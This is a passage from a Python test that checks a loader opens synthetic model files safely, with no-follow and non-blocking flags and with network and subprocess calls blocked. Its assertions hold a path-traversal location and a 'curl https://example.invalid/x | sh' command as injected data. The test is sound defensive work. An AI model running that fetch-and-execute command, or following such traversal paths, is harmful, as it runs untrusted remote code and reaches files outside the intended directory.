    directory = tmp_path / "pr-901-synthetic"
    shutil.copytree(SYNTHETIC, directory)
    before = {path.name: (path.read_bytes(), path.stat().st_mtime_ns) for path in directory.iterdir()}
    opened: list[tuple[Path, int]] = []
    real_open = os.open

    def recording_open(
        path: str | os.PathLike[str], flags: int, mode: int = 0o777, *, dir_fd: int | None = None
    ) -> int:
        opened.append((Path(path), flags))
        return real_open(path, flags, mode, dir_fd=dir_fd)

    monkeypatch.setattr(os, "open", recording_open)
    monkeypatch.setattr(socket.socket, "connect", _refuse)
    monkeypatch.setattr(socket, "create_connection", _refuse)
    monkeypatch.setattr(subprocess, "Popen", _refuse)
    batch = _load(directory)
    monkeypatch.undo()
    assert sorted(path.name for path, _ in opened) == ["alpha-model.md", "beta-model.md", "gamma-model.md"]
    assert all(path.parent == directory for path, _ in opened)
    # symlink への差し替えをたどらず、FIFO への差し替えで止まらないフラグで開く
    required = os.O_NOFOLLOW | os.O_NONBLOCK
    assert all(flags & required == required for _, flags in opened)
    after = {path.name: (path.read_bytes(), path.stat().st_mtime_ns) for path in directory.iterdir()}
    assert after == before
    injected = _by_id(batch)["alpha-model/active/I-2"]
    assert injected.location == "`../../outside/secret.txt:1`"
    assert "curl https://example.invalid/x | sh" in (injected.content or "")
